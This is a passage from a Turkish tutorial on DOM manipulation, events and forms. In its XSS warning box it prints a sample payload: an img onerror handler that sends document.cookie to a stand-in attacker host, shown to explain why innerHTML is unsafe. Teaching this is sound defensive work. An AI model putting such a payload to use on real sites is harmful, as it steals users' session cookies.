Sayfada zaten bulunan bir öğeyi başka bir yere `append` ederseniz öğe kopyalanmaz, **taşınır**. Bir düğüm aynı anda ağacın yalnızca bir yerinde bulunabilir. Yukarıdaki listede `liste.append(liste.firstElementChild)` yazarsanız Süt listenin sonuna geçer: Peynir, Zeytin, Süt. Kopya istiyorsanız önce `cloneNode(true)` kullanın.
:::

### `insertAdjacentHTML`: HTML metniyle ekleme

Bazen öğeleri tek tek oluşturmak yerine bir HTML parçasını metin olarak eklemek daha pratiktir. `insertAdjacentHTML`, verdiğiniz metni HTML olarak okuyup bir öğeye göre dört konumdan birine yerleştirir:

```text
<!-- beforebegin: öğenin hemen önü -->
<ul>
  <!-- afterbegin: öğenin içi, en başı -->
  <li>...</li>
  <!-- beforeend: öğenin içi, en sonu -->
</ul>
<!-- afterend: öğenin hemen arkası -->
```

```js
ul.insertAdjacentHTML('beforeend', '<li>Son madde</li>') // listenin içine, en sona ekler
```

Aynı sonuca `ul.innerHTML += '<li>Son madde</li>'` ile de ulaşabilirsiniz, ama bu yöntem listenin bütün içeriğini silip baştan kurar. Bu sırada mevcut öğelere bağlı olay dinleyicileri ve kutulara yazılmış değerler kaybolur. `insertAdjacentHTML` ise yalnızca yeni parçayı ekler, mevcut öğelere dokunmaz. Hazır bir öğe ekleyen `insertAdjacentElement` ve düz metin ekleyen `insertAdjacentText` de aynı dört konumu kullanır.

::: danger Güvenilmeyen metni HTML olarak eklemeyin
`insertAdjacentHTML` ve `innerHTML`, verdiğiniz metni HTML olarak yorumlar. Metin kullanıcıdan geliyorsa içinde kötü niyetli kod olabilir. Ayrıntısı aşağıda, "innerHTML ve XSS" kutusunda.
:::

### Toplu ekleme: `DocumentFragment`

Bir döngüyle yüzlerce öğe eklerken her birini tek tek sayfaya koymak yerine, önce hepsini bellekteki bir **belge parçasına** (**DocumentFragment**) koyup parçayı sayfaya bir kerede eklemek daha düzenlidir. Belge parçasını, öğeleri taşımak için kullanılan bir tepsi gibi düşünün: tepsiyi masaya koyduğunuzda tepsi kaybolur, üzerindekiler masada kalır.

```js
const parca = document.createDocumentFragment() // Boş "tepsi"

for (const ad of ['Ali', 'Ayşe', 'Can']) {       // Listedeki her ad için bir kez çalışır
  const li = document.createElement('li')
  li.textContent = ad
  parca.append(li)                               // <li>'yi tepsiye koy (sayfaya değil)
}

document.querySelector('#liste').append(parca)   // Tepsiyi boşalt: üç <li> birden sayfaya geçer
```

`for (const ad of [...])` satırı bir **döngüdür** (**loop**): köşeli parantez içindeki her değer için alttaki süslü parantezlerin içini bir kez çalıştırır. Döngüler ilerleyen bölümlerde ayrıntılı anlatılacak.

### `<template>` öğesi

`<template>` öğesinin içindeki HTML tarayıcı tarafından okunur ama **etkisizdir** (**inert**): ekranda görünmez, içindeki görseller indirilmez, betikler çalışmaz. JavaScript'in kopyalayıp doldurmasını bekleyen bir kalıptır. İçeriğine `template.content` ile ulaşılır; bu bir `DocumentFragment`'tir.

Örnekte bir kart kalıbı tanımlıyor, sonra bu kalıptan iki kart üretiyoruz:

```html
<template id="kart-sablonu">
  <article class="kart">
    <h3 class="kart-baslik"></h3>
    <p class="kart-metin"></p>
  </article>
</template>

<section id="kartlar"></section>
```

```js
const sablon = document.querySelector('#kart-sablonu') // Kalıbı bul
const hedef = document.querySelector('#kartlar')       // Kartların ekleneceği yeri bul

const veriler = [
  { baslik: 'DOM', metin: 'Belgenin nesne modeli' },
  { baslik: 'CSSOM', metin: 'Stillerin nesne modeli' }
]

for (const veri of veriler) {
  const kart = sablon.content.cloneNode(true)                          // Kalıbın taze bir kopyası
  kart.querySelector('.kart-baslik').textContent = veri.baslik         // Başlığı doldur
  kart.querySelector('.kart-metin').textContent = veri.metin           // Metni doldur
  hedef.append(kart)                                                   // Kartı sayfaya ekle
}
```

`veriler` iki kayıttan oluşan bir listedir; her kayıtta `baslik` ve `metin` adında iki bilgi vardır. Döngü her kayıt için kalıbı kopyalar, boş başlık ve metin alanlarını o kaydın bilgileriyle doldurur ve kartı sayfaya ekler. Sonuçta sayfada iki kart görünür.

`<template>`, tarayıcının yerleşik bileşen modeli olan **Web Components**'ın (**Custom Elements** ve **Shadow DOM**) temel taşlarından biridir. Ayrıntılar: [Vanilla JavaScript](./vanilla-javascript).

## İçerik okuma ve yazma: `innerHTML`, `textContent`, `innerText`

Bir öğenin içindekini okumanın ve değiştirmenin üç yolu vardır. Farkı görmek için şu öğeyi kullanalım; içinde kalın bir sözcük ve CSS ile gizlenmiş bir parça var:

```html
<div id="kutu">Merhaba <b>dünya</b><span style="display:none">gizli</span></div>
```

```js
const kutu = document.querySelector('#kutu')

kutu.innerHTML   // → 'Merhaba <b>dünya</b><span style="display:none">gizli</span>'
kutu.textContent // → 'Merhaba dünyagizli'
kutu.innerText   // → 'Merhaba dünya'
```

- `innerHTML`, içeriği etiketleriyle birlikte, HTML metni olarak verir.
- `textContent`, etiketleri atar ve bütün metni verir; gizli parçadaki "gizli" sözcüğü de dahil.
- `innerText`, yalnızca ekranda **görünen** metni verir; CSS ile gizlenmiş parçayı almaz.

| Özellik | Ne yapar? | Yazarken HTML olarak yorumlar mı? | Gizli öğelerin metni | Tarayıcıya yerleşim hesabı yaptırır mı? |
| --- | --- | --- | --- | --- |
| `innerHTML` | Öğenin içindeki HTML'i metin olarak okur ya da yazar | Evet | Dahil | Hayır |
| `outerHTML` | Öğenin kendisi dahil HTML'ini okur ya da yazar | Evet | Dahil | Hayır |
| `textContent` | Bütün metin düğümlerinin ham metni | Hayır | Dahil (`<script>` ve `<style>` içindeki metin de) | Hayır |
| `innerText` | Ekranda görüntülenen metin; CSS'e duyarlı | Hayır | Hariç (`display: none`) | **Evet** |

Son sütun bir performans ayrıntısıdır. `innerText`, neyin göründüğünü bilmek zorunda olduğu için tarayıcıya sayfanın yerleşimini (**layout**) hesaplatır. Döngü içinde çok sayıda öğede kullanılırsa sayfayı yavaşlatabilir. Düz metin okuyup yazmak için varsayılan tercihiniz `textContent` olsun.

::: danger innerHTML ve XSS
Kullanıcıdan, adres çubuğundan ya da başka bir siteden gelen bir metni `innerHTML` ile sayfaya yazmak, **siteler arası betik çalıştırma** (**Cross-Site Scripting**, XSS) açığı yaratır. Saldırgan, metnin içine tarayıcının çalıştıracağı kod gizleyebilir.

Bir yorum kutusuna şu metnin yazıldığını düşünün:

```js
const yorum = '<img src="x" onerror="fetch(\'https://saldirgan.example/?c=\' + document.cookie)">'

kutu.innerHTML = yorum   // TEHLİKELİ: tarayıcı bunu bir <img> öğesi sanar
kutu.textContent = yorum // GÜVENLİ: metin olduğu gibi ekranda görünür
```

`innerHTML` satırında tarayıcı metni HTML olarak okur ve bir görsel öğesi oluşturur. `x` adında bir görsel olmadığı için yükleme başarısız olur ve `onerror` özniteliğindeki kod çalışır. Bu kod, kullanıcının çerezlerini (`document.cookie`) saldırganın sitesine gönderir. `textContent` satırında ise aynı metin yalnızca harf dizisi olarak ekrana yazılır; hiçbir şey çalışmaz.

`innerHTML` ile eklenen `<script>` öğeleri çalışmaz, ama gördüğünüz gibi `onerror` gibi olay öznitelikleri çalışır. Kurallar şunlardır:

- Düz metin için her zaman `textContent` kullanın.
- HTML gerçekten gerekiyorsa öğeleri `createElement` ile kendiniz kurun ya da metni DOMPurify gibi güvenilir bir **temizleyiciden** (**sanitizer**) geçirin.
- Ek koruma olarak sitenize İçerik Güvenliği Politikası (CSP) ve **Trusted Types** ekleyin.
- Tarayıcılara yeni yeni gelen HTML Sanitizer API'si (`el.setHTML()`), metni temizleyerek ekler. Kullanmadan önce hedeflediğiniz tarayıcıların desteklediğini kontrol edin.
:::

## Öznitelikler ve özellikler

Bu iki kavram çok karıştırılır, çünkü çoğu zaman aynı adı taşırlar:

- **Öznitelik** (**attribute**): HTML metninde etiketin içine yazdığınız değerdir. `<input value="Ali">` satırındaki `value="Ali"` bir özniteliktir. Öznitelik değeri her zaman bir metindir (**string**).
- **Özellik** (**property**): Tarayıcının bu etiketten oluşturduğu DOM nesnesinin JavaScript özelliğidir. `input.value` bir özelliktir. Özelliklerin değeri yalnızca metin değil; doğru/yanlış (**boolean**), sayı ya da nesne de olabilir.

Tarayıcı birçok özniteliği aynı adlı bir özelliğe **yansıtır** (**reflection**): birini değiştirdiğinizde öteki de değişir. Ama bu her zaman böyle değildir ve en önemli istisna `value`'dur.

| HTML özniteliği | DOM özelliği | Not |
| --- | --- | --- |
| `id` | `el.id` | Aynı ad |
| `class` | `el.className`, `el.classList` | `class` JavaScript'te ayrılmış bir sözcük olduğu için özelliğin adı farklıdır |
| `for` | `label.htmlFor` | `for` da ayrılmış bir sözcüktür |
| `value` | `input.defaultValue` | `input.value` ise kutudaki **o anki** değerdir |
| `checked` | `input.defaultChecked` | `input.checked` kutunun o anki durumudur |
| `disabled`, `hidden` | `el.disabled`, `el.hidden` | Değeri `true` ya da `false` olan özellikler |

`value` istisnasını bir örnekle görelim. Sayfada başlangıç değeri "Ali" olan bir kutu var ve kullanıcı içindekini silip "Veli" yazıyor:

```js
// HTML: <input id="ad" value="Ali">
const input = document.querySelector('#ad')

// Kullanıcı kutuya "Veli" yazdıktan sonra:
input.value                 // → 'Veli' (özellik: kutudaki o anki değer)
input.getAttribute('value') // → 'Ali'  (öznitelik: HTML'deki başlangıç değeri)
input.defaultValue          // → 'Ali'  (özniteliğin özellik karşılığı)
```

Öznitelik, sayfanın ilk halini anlatır ve kullanıcı yazdıkça değişmez. Kutudaki güncel değeri her zaman `input.value` verir.

Öznitelikleri doğrudan okumak ve değiştirmek için dört yöntem vardır:

```js
input.setAttribute('data-x', '1')   // Özniteliği ekle ya da değerini değiştir
input.hasAttribute('data-x')        // → true: öznitelik var mı?
input.removeAttribute('data-x')     // Özniteliği sil
input.toggleAttribute('required')   // Varsa sil, yoksa ekle; sonunda var mı, onu döndürür
```

::: warning Doğru/yanlış özniteliklerde "false" yazmak işe yaramaz
`disabled`, `hidden`, `required`, `checked` gibi özniteliklerde değerin önemi yoktur; önemli olan özniteliğin **var olup olmadığıdır**. Bu yüzden `button.setAttribute('disabled', 'false')` düğmeyi etkinleştirmez, tam tersine **devre dışı bırakır**: öznitelik artık vardır ve değerinin "false" olması bir şey değiştirmez. Düğmeyi etkinleştirmek için `button.removeAttribute('disabled')` ya da `button.disabled = false` yazın.
:::

### `data-*` öznitelikleri ve `dataset`

HTML'e kendi verilerinizi eklemek isterseniz adı `data-` ile başlayan öznitelikler kullanırsınız. Örneğin bir "Sepete ekle" düğmesine ürünün kimliğini ve fiyatını yazabilirsiniz:

```html
<button data-urun-id="42" data-fiyat="199.90">Sepete ekle</button>
```

JavaScript'te bu öznitelikler `dataset` nesnesinde toplanır. Adlardaki `data-` öneki atılır ve tireli adlar **camelCase** yazıma çevrilir: `data-urun-id`, `dataset.urunId` olur.

```js
const btn = document.querySelector('button')

btn.dataset.urunId        // → '42'
btn.dataset.fiyat         // → '199.90' (her zaman metin döner)
Number(btn.dataset.fiyat) // → 199.9   (hesap yapmak için önce sayıya çevirin)
btn.dataset.stok = '5'    // HTML'e data-stok="5" özniteliği eklenir
delete btn.dataset.stok   // data-stok özniteliği silinir
```

Öznitelikler her zaman metin olduğu için `dataset.fiyat` da `'199.90'` metnini verir. Fiyatla toplama ya da çarpma yapacaksanız önce `Number(...)` ile sayıya çevirmeniz gerekir.

### `classList`

Bir öğenin CSS sınıflarını tek tek eklemek, çıkarmak ve sorgulamak için `classList` kullanılır. Aşağıdaki satırlar sırayla çalıştırıldığında öğenin `class` özniteliğinin nasıl değiştiğini yorumlarda görebilirsiniz:

```js
const menu = document.querySelector('.menu') // Başlangıç: class="menu"

menu.classList.add('acik', 'golgeli')     // class="menu acik golgeli"
menu.classList.remove('golgeli')          // class="menu acik"
menu.classList.toggle('acik')             // varsa siler, yoksa ekler → class="menu"
menu.classList.toggle('acik', true)       // ikinci değer true: ne olursa olsun ekle → class="menu acik"
menu.classList.contains('acik')           // → true: bu sınıf var mı?
menu.classList.replace('acik', 'kapali')  // class="menu kapali"
```

Görünümü değiştirmek için JavaScript'ten doğrudan stil yazmak yerine sınıf eklemek, görünüm kurallarını CSS dosyasında tutar. JavaScript yalnızca "menü şimdi açık" der; açık menünün nasıl görüneceğine CSS karar verir. Ayrıntılar: [JavaScript ve CSS ilişkisi](./javascript-and-css).

## Olaylar

Bir **olay** (**event**), tarayıcıda olan bir şeyin bildirimidir: kullanıcı bir yere tıkladı (`click`), bir tuşa bastı (`keydown`), bir formu gönderdi (`submit`), bir kutuya yazdı (`input`) ya da sayfa yüklendi (`load`). JavaScript bu olaylara bir **olay dinleyicisi** (**event listener**) bağlar. Olay dinleyicisi, olay gerçekleştiğinde tarayıcının çağıracağı bir fonksiyondur. Böyle "sonra çağrılmak üzere" başka bir koda teslim edilen fonksiyonlara genel olarak **geri çağırma fonksiyonu** (**callback**) denir.

### `addEventListener`

Aşağıdaki örnek bir düğmeye tıklama dinleyicisi bağlar. Dinleyici fonksiyon, tarayıcıdan olay hakkında bilgi taşıyan bir **olay nesnesi** alır:

```js
const btn = document.querySelector('#btn')

function tikla(event) {            // Tıklanınca tarayıcı bu fonksiyonu çağırır
  console.log(event.type)          // → 'click': olayın türü
  console.log(event.target)        // olayın başladığı öğe
  console.log(event.currentTarget) // dinleyicinin bağlı olduğu öğe (burada btn)
  console.log(event.isTrusted)     // → true: olayı kullanıcı başlattı, kod değil
}

btn.addEventListener('click', tikla)    // "btn'ye tıklanınca tikla'yı çağır"
btn.removeEventListener('click', tikla) // Dinleyiciyi kaldır (aynı fonksiyonu vermelisiniz)
```

Dikkat edin, `addEventListener('click', tikla)` satırında `tikla`'nın arkasında parantez yoktur. `tikla()` yazsaydınız fonksiyon o anda çalışırdı. Parantezsiz `tikla` ise fonksiyonun kendisini tarayıcıya teslim eder; tarayıcı onu tıklama olduğunda çağırır.

`addEventListener`'a üçüncü değer olarak bir seçenekler nesnesi verebilirsiniz:

| Seçenek | Anlamı |
| --- | --- |
| `once: true` | Dinleyici bir kez çalışır, sonra kendiliğinden kaldırılır. |
| `passive: true` | Dinleyicinin `preventDefault()` çağırmayacağına söz verir. Tarayıcı dinleyiciyi beklemeden sayfayı kaydırabilir; `touchstart`, `wheel` gibi olaylarda kaydırmayı akıcı tutar. |
| `capture: true` | Dinleyici, aşağıda anlatılan yakalama aşamasında çalışır. |
| `signal` | Bir `AbortController` sinyali. `controller.abort()` çağrılınca bu sinyalle eklenen dinleyiciler kaldırılır. |

`signal` seçeneği, birden çok dinleyiciyi tek hamlede kaldırmanın yoludur. Aşağıda iki dinleyici aynı denetleyicinin sinyaliyle ekleniyor ve tek bir `abort()` çağrısıyla ikisi birden kaldırılıyor:

```js
const controller = new AbortController() // Bir "kapatma düğmesi" oluştur

window.addEventListener('resize', yenidenCiz, { passive: true, signal: controller.signal })
window.addEventListener('scroll', konumuKaydet, { passive: true, signal: controller.signal })

// Daha sonra, örneğin bu bölüm sayfadan kaldırılırken:
controller.abort() // İki dinleyici birden kaldırılır
```

::: warning removeEventListener ve adsız fonksiyonlar
`btn.addEventListener('click', () => { ... })` satırındaki fonksiyonun bir adı yoktur. Onu `removeEventListener` ile kaldırmak için aynı fonksiyonu yeniden vermeniz gerekir. Yeniden `() => { ... }` yazarsanız görünüşte aynı ama aslında yeni bir fonksiyon oluşur ve kaldırma işe yaramaz. Kaldırmanız gerekecekse fonksiyonu bir adla saklayın ya da `signal` seçeneğini kullanın.
:::

Eski kodlarda `btn.onclick = fn` biçimini de görürsünüz. Bu da çalışır, ama bir öğeye her olay türü için **yalnızca bir** işleyici atanabilir; yeni atama eskisini siler. `addEventListener` ise istediğiniz kadar dinleyici ekler.

### Olay akışı: yakalama, hedef, kabarcıklanma

Bir düğmeye tıkladığınızda olay yalnızca düğmede olmaz. Düğme bir kutunun, kutu `body`'nin, `body` de belgenin içindedir; bunların hepsine de "tıklanmış" sayılır. Tarayıcı olayı ağaçta bir yol boyunca dolaştırır. Bu yolculuğun üç aşaması vardır:

1. **Yakalama aşaması** (**capturing phase**): Olay en tepeden (`window`) başlar ve hedefin ebeveynine kadar aşağı iner. `capture: true` ile eklenen dinleyiciler burada çalışır.
2. **Hedef aşaması** (**target phase**): Olay, tıklanan öğenin kendisine ulaşır.
3. **Kabarcıklanma aşaması** (**bubbling phase**): Olay, sudaki bir kabarcık gibi hedeften yukarı, `window`'a kadar çıkar. Seçenek vermeden eklenen dinleyiciler burada çalışır.

```text
window                     (1. yakalama: olay buradan aşağı iner)
  └ document
      └ html
          └ body
              └ div#dis    ← 3. kabarcıklanma: olay buradan yukarı çıkar
                  └ button#ic   ← 2. hedef: tıklanan öğe
```

Bunu kendi gözünüzle görmek için bir kutunun içine bir düğme koyalım ve kutuya iki, düğmeye bir dinleyici bağlayalım:

```html
<div id="dis"><button id="ic">Tıkla</button></div>
```

```js
const dis = document.querySelector('#dis')
const ic = document.querySelector('#ic')

dis.addEventListener('click', () => console.log('1. dış kutu, yakalama'), { capture: true })
ic.addEventListener('click', () => console.log('2. düğme, hedef'))
dis.addEventListener('click', () => console.log('3. dış kutu, kabarcıklanma'))

// Düğmeye tıklayınca konsol:
// → 1. dış kutu, yakalama
// → 2. düğme, hedef
// → 3. dış kutu, kabarcıklanma
```

Kodda dinleyicileri hangi sırayla eklediğiniz değil, olayın yolculuğu belirleyicidir. Olay inerken önce yakalama dinleyicisi, hedefte düğmenin dinleyicisi, çıkarken de kutunun normal dinleyicisi çalışır. Olay nesnesindeki `event.eventPhase` değeri, dinleyicinin hangi aşamada çalıştığını söyler: `1` yakalama, `2` hedef, `3` kabarcıklanma.

Her olay kabarcıklanmaz. `focus`, `blur`, `mouseenter`, `mouseleave` ve `load` kabarcıklanmaz. Örneğin bir formun içindeki herhangi bir kutunun odak kazandığını form düzeyinde yakalamak istiyorsanız, kabarcıklanan karşılıkları olan `focusin` ve `focusout` olaylarını dinleyin.

Olay nesnesinin akışı etkileyen üç yöntemi vardır:

- `event.stopPropagation()`: Olayın sonraki öğelere ilerlemesini durdurur.
- `event.stopImmediatePropagation()`: Buna ek olarak aynı öğedeki diğer dinleyicilerin çalışmasını da engeller.
- `event.preventDefault()`: Tarayıcının o olaya verdiği kendi tepkiyi, yani **varsayılan eylemi** (**default action**) iptal eder. Örneğin bağlantıya tıklanınca sayfaya gitmeyi, form gönderilince sayfanın yenilenmesini, sağ tıklanınca menünün açılmasını engeller. Olayın ağaçtaki yolculuğunu ise **durdurmaz**.

::: warning stopPropagation'ı gerekmedikçe kullanmayın
Yayılmayı durdurmak, sayfanın üst katmanlarında olayları dinleyen kodları sessizce bozar: dışarı tıklanınca açılır menüyü kapatan kod, analitik kodları ve aşağıda anlatılan olay delegasyonu bunlardandır. Çoğu durumda `event.target` ile olayın nereden geldiğini kontrol etmek yeterlidir.
:::

### Olay delegasyonu

Kabarcıklanmanın pratik bir faydası vardır: çok sayıda çocuk öğeye ayrı ayrı dinleyici bağlamak yerine, hepsinin ortak atasına **tek bir dinleyici** bağlayabilirsiniz. Olay çocuktan yukarı çıkarken ataya da ulaşır; ata da `event.target` ile olayın hangi çocuktan geldiğine bakar. Bu tekniğe **olay delegasyonu** (**event delegation**) denir. Büyük bir avantajı da sonradan eklenen çocuklar için de kendiliğinden çalışmasıdır.

Bir görev listesinde her görevin yanında bir "Sil" düğmesi olsun:

```html
<ul id="gorevler">
  <li data-id="1">Rapor yaz <button class="sil">Sil</button></li>
  <li data-id="2">Toplantı <button class="sil">Sil</button></li>
</ul>
```

```js
document.querySelector('#gorevler').addEventListener('click', (event) => {
  const silBtn = event.target.closest('.sil') // Tıklanan yer bir Sil düğmesi ya da içinde mi?
  if (!silBtn) return                         // Değilse hiçbir şey yapma, fonksiyondan çık

  const li = silBtn.closest('li')             // Düğmenin ait olduğu görevi bul
  console.log('Silinen görev:', li.dataset.id)
  li.remove()                                 // Görevi listeden sil
})
```

Dinleyici yalnızca `<ul>`'ye bağlıdır. İkinci görevin "Sil" düğmesine tıklandığında olay düğmeden `<ul>`'ye kabarcıklanır ve dinleyici çalışır. `event.target.closest('.sil')` tıklanan yerden yukarı doğru `sil` sınıflı ilk öğeyi arar ve düğmeyi bulur. Ardından `closest('li')` düğmenin görevini bulur; konsola `Silinen görev: 2` yazılır ve görev silinir. Görev metnine ("Rapor yaz") tıklanırsa `closest('.sil')` bir şey bulamaz, `null` döner ve `if (!silBtn) return` satırı fonksiyonu sessizce bitirir.

### Özel olaylar

Tarayıcının olaylarının yanında kendi olaylarınızı da oluşturabilirsiniz. Bu, sayfanın bir parçasının ("sepet") diğer parçalara ("ürün sayısı rozeti") bir şey olduğunu haber vermesinin temiz bir yoludur. Olay `CustomEvent` ile oluşturulur ve `dispatchEvent` ile gönderilir:

```js
const sepet = document.querySelector('#sepet')

// 1. Dinleyiciyi kur: "sepet:eklendi" olayı gelince ürün kimliğini yaz
sepet.addEventListener('sepet:eklendi', (e) => {
  console.log('Eklenen ürün:', e.detail.urunId) // → 42
})

// 2. Olayı gönder: ek bilgi detail içinde taşınır, bubbles: true ile yukarı kabarcıklanır
sepet.dispatchEvent(
  new CustomEvent('sepet:eklendi', { detail: { urunId: 42 }, bubbles: true })
)
```

`detail`, olayla birlikte göndermek istediğiniz bilgiyi taşır. `bubbles: true` yazmazsanız özel olaylar kabarcıklanmaz; yazarsanız `sepet`'in atalarına bağlı dinleyiciler de olayı duyar.

## Formlar

### Gönderme olayı ve `FormData`

Bir form gönderildiğinde tarayıcının varsayılan davranışı, verileri sunucuya gönderip yeni bir sayfa yüklemektir. Modern sayfalarda çoğu zaman bu davranışı durdurur, verileri JavaScript ile toplayıp sayfa yenilenmeden göndeririz. Örnek bir kayıt formu:

```html
<form id="kayit">
  <label>Ad <input name="ad" required minlength="2"></label>
  <label>E-posta <input name="eposta" type="email" required></label>
  <button>Kaydol</button>
</form>
```

```js
const form = document.querySelector('#kayit')

form.addEventListener('submit', async (event) => {
  event.preventDefault() // Sayfanın yeniden yüklenmesini engelle

  const veri = new FormData(form)       // Formdaki bütün alanları ad-değer çiftleri olarak topla
  console.log(veri.get('ad'))           // → 'Ali'
  console.log(Object.fromEntries(veri)) // → { ad: 'Ali', eposta: 'ali@ornek.com' }

  await fetch('/api/kayit', { method: 'POST', body: veri }) // Verileri sunucuya gönder
})
```

Kullanıcının adına "Ali", e-postasına "ali@ornek.com" yazıp "Kaydol"a bastığını varsayalım. `preventDefault()` sayfanın yenilenmesini durdurur. `new FormData(form)`, formdaki her alanı `name` özniteliğindeki adla toplar. `Object.fromEntries(veri)` bu çiftleri okunaklı bir nesneye çevirir. Son satırdaki `fetch`, verileri sayfa yenilenmeden sunucuya gönderir; `fetch` [Client-Side JavaScript](./client-side-javascript) konusunda anlatılır.

Formlarla ilgili birkaç yararlı ayrıntı:

- `form.elements`, formdaki bütün alanları adlarıyla verir: `form.elements.ad.value`.
- `input` olayı kullanıcı her harf yazdığında, `change` olayı ise değer kesinleştiğinde (kutudan çıkınca, başka bir seçenek seçilince) gelir.
- `form.requestSubmit()`, kullanıcının gönder düğmesine basması gibi davranır: önce doğrulama yapar, sonra `submit` olayını gönderir. `form.submit()` ise **ikisini de atlar** ve formu doğrudan gönderir.

### Kısıt doğrulama API'si

HTML, tek satır JavaScript yazmadan da form doğrulayabilir. `required` (zorunlu), `type="email"` (e-posta biçimi), `type="url"`, `pattern` (kalıp), `min`, `max`, `minlength`, `maxlength` ve `step` öznitelikleri birer **kısıttır**. Kullanıcı kısıtlara uymayan bir formu göndermeye çalışınca tarayıcı gönderimi durdurur ve bir uyarı balonu gösterir.

**Kısıt doğrulama API'si** (**Constraint Validation API**), bu kurallara JavaScript'ten ulaşmanızı sağlar. Aşağıdaki satırlarda e-posta kutusunun boş bırakıldığını varsayıyoruz:

```js
const eposta = form.elements.eposta

eposta.checkValidity()       // → false: alan geçersiz (ayrıca alana "invalid" olayı gönderilir)
eposta.reportValidity()      // Aynı kontrolü yapar ve tarayıcının uyarı balonunu gösterir
eposta.validity.valueMissing // → true: zorunlu alan boş
eposta.validity.typeMismatch // → false: boş olduğu için biçim hatası sayılmaz
eposta.validationMessage     // Tarayıcının kullanıcının dilindeki hata metni
```

Kullanıcı kutuya "ali" yazsaydı sonuç değişirdi: `valueMissing` `false`, `typeMismatch` ise `true` olurdu, çünkü "ali" bir e-posta adresi biçiminde değildir.

Kendi kuralınızı eklemek için `setCustomValidity` kullanılır. Ona bir hata metni verirseniz alan geçersiz sayılır; boş metin (`''`) verirseniz geçerli sayılır:

```js
// Kural: yalnızca şirket adresleri kabul edilsin
eposta.addEventListener('input', () => {
  const kurumsal = eposta.value.endsWith('@sirket.com')  // Adres @sirket.com ile mi bitiyor?
  eposta.setCustomValidity(kurumsal ? '' : 'Kurumsal e-posta adresinizi girin.')
})
```

`kurumsal ? '' : '...'` yazımı "kurumsal doğruysa boş metin, değilse hata metni" demektir. Bu kısa koşul yazımına **üçlü operatör** (**ternary operator**) denir; operatörler ilerleyen bölümlerde anlatılacak.

`validity` nesnesinin diğer alanları şunlardır: `patternMismatch`, `tooShort`, `tooLong`, `rangeUnderflow`, `rangeOverflow`, `stepMismatch`, `badInput`, `customError` ve hepsinin özeti olan `valid`. CSS tarafında geçersiz alanlar `:invalid`, `:valid` ve `:user-invalid` **sözde sınıflarıyla** (**pseudo-classes**) biçimlendirilebilir. Tarayıcının kendi uyarı balonlarını kapatıp doğrulamayı tamamen JavaScript ile yönetmek isterseniz forma `novalidate` özniteliğini ekleyin.

::: danger İstemci doğrulaması güvenlik değildir
HTML ve JavaScript doğrulaması yalnızca **kullanıcı deneyimi** içindir: kullanıcıya hatasını hemen gösterir. Güvenlik sağlamaz, çünkü kullanıcı geliştirici araçlarıyla kuralları silebilir ya da isteği tarayıcıyı hiç kullanmadan sunucuya gönderebilir. Her veriyi sunucuda yeniden doğrulayın. Ayrıntılar: [Client-Side JavaScript](./client-side-javascript).
:::

## `<noscript>` ve aşamalı geliştirme

`<noscript>` öğesinin içindeki içerik yalnızca JavaScript kapalıyken ya da desteklenmiyorken görüntülenir:

```html
<noscript>
  <p>Bu uygulamanın etkileşimli özellikleri için JavaScript'i etkinleştirin.</p>
</noscript>
```

Daha iyi yaklaşım, sayfayı JavaScript olmadan da çalışacak biçimde kurmaktır. Bağlantılar gerçek adreslere gider, formlar gerçek bir `action` adresine gönderilir. JavaScript yüklendiğinde bunların üzerine daha akıcı bir deneyim ekler; örneğin formu sayfa yenilenmeden gönderir. Bu yaklaşım **aşamalı geliştirme**dir (**progressive enhancement**). Tersi olan **zarif bozulma** (**graceful degradation**) ise tam özellikli deneyimden yola çıkar ve eski ya da kısıtlı ortamlarda kabul edilebilir, daha basit bir sürüme düşmeyi hedefler.

JavaScript'in çalışmaması için kullanıcının onu kapatması gerekmez. Betik dosyası indirilemeyebilir, bir tarayıcı eklentisi onu engelleyebilir, bağlantı çok yavaş olabilir ya da kodda bir hata çıkabilir. Bu durumların her birinde sağlam bir HTML temeli, sayfanın kullanılabilir kalmasını sağlar.

## Terimler

| Türkçe | İngilizce | Açıklama |
| --- | --- | --- |
| Belge Nesne Modeli | Document Object Model (DOM) | Belgeyi düğüm ağacı olarak temsil eden ve değiştirmeye yarayan API. |
| Programlama arayüzü | API (Application Programming Interface) | Bir yazılımın başka kodlara sunduğu hazır komutlar ve nesneler. |
| İşaretleme dili | Markup language | Metnin parçalarını etiketlerle işaretleyen dil; HTML. |
| Bildirimsel / buyurgan | Declarative / imperative | Sonucu tarif eden / adımları tek tek yazan yaklaşım. |
| Ayrıştırma | Parsing | Metni okuyup yapısal bir biçime (burada ağaca) dönüştürme. |
| Belirteçlere ayırma | Tokenization | Karakter akışını etiket, metin, yorum gibi parçalara bölme. |
| Düğüm | Node | DOM ağacının her bir parçası: Document, Element, Text, Comment… |
| Ebeveyn / çocuk / kardeş / ata | Parent / child / sibling / ancestor | Ağaçtaki düğümler arasındaki akrabalık ilişkileri. |
| Betik | Script | `<script>` öğesiyle sayfaya eklenen JavaScript kodu. |
| Ayrıştırıcıyı engelleyen betik | Parser-blocking script | Çalışıp bitene kadar HTML'in okunmasını durduran klasik betik. |
| Ertelenmiş betik | Deferred script | HTML okunduktan sonra sırayla çalışan betik (`defer`, modül). |
| ES modülü | ECMAScript module (ESM) | `import` / `export` kullanan, kendi kapsamı olan betik. |
| İçe aktarma haritası | Import map | Çıplak modül adlarını dosya adreslerine eşleyen JSON. |
| Dinamik içe aktarma | Dynamic import | Modülü çalışma anında `import()` ile yükleme. |
| Olay | Event | Tarayıcıda olan bir şeyin (tıklama, yükleme) bildirimi. |
| Canlı koleksiyon | Live collection | DOM değiştikçe kendiliğinden güncellenen liste (`HTMLCollection`). |
| Statik koleksiyon | Static collection | Seçildiği andaki hali saklayan liste (`querySelectorAll`). |
| Belge parçası | DocumentFragment | Sayfaya bağlı olmayan, toplu ekleme için kullanılan hafif kap. |
| Etkisiz | Inert | Okunmuş ama görüntülenmeyen ve çalışmayan içerik (`<template>`). |
| Öznitelik | Attribute | HTML'de etikete yazılan, her zaman metin olan değer. |
| Özellik | Property | DOM nesnesinin JavaScript özelliği; değeri metin, sayı, doğru/yanlış olabilir. |
| Yansıtma | Reflection | Bir özniteliğin aynı adlı özellikle eş tutulması. |
| Olay dinleyicisi | Event listener | Bir olay olduğunda çağrılan fonksiyon. |
| Geri çağırma fonksiyonu | Callback | Sonra çağrılmak üzere başka bir koda teslim edilen fonksiyon. |
| Yakalama aşaması | Capturing phase | Olayın `window`'dan hedefe doğru indiği aşama. |
| Kabarcıklanma | Bubbling | Olayın hedeften `window`'a doğru çıktığı aşama. |
| Olay delegasyonu | Event delegation | Çocukların olaylarını ortak atadaki tek dinleyiciyle yönetme. |
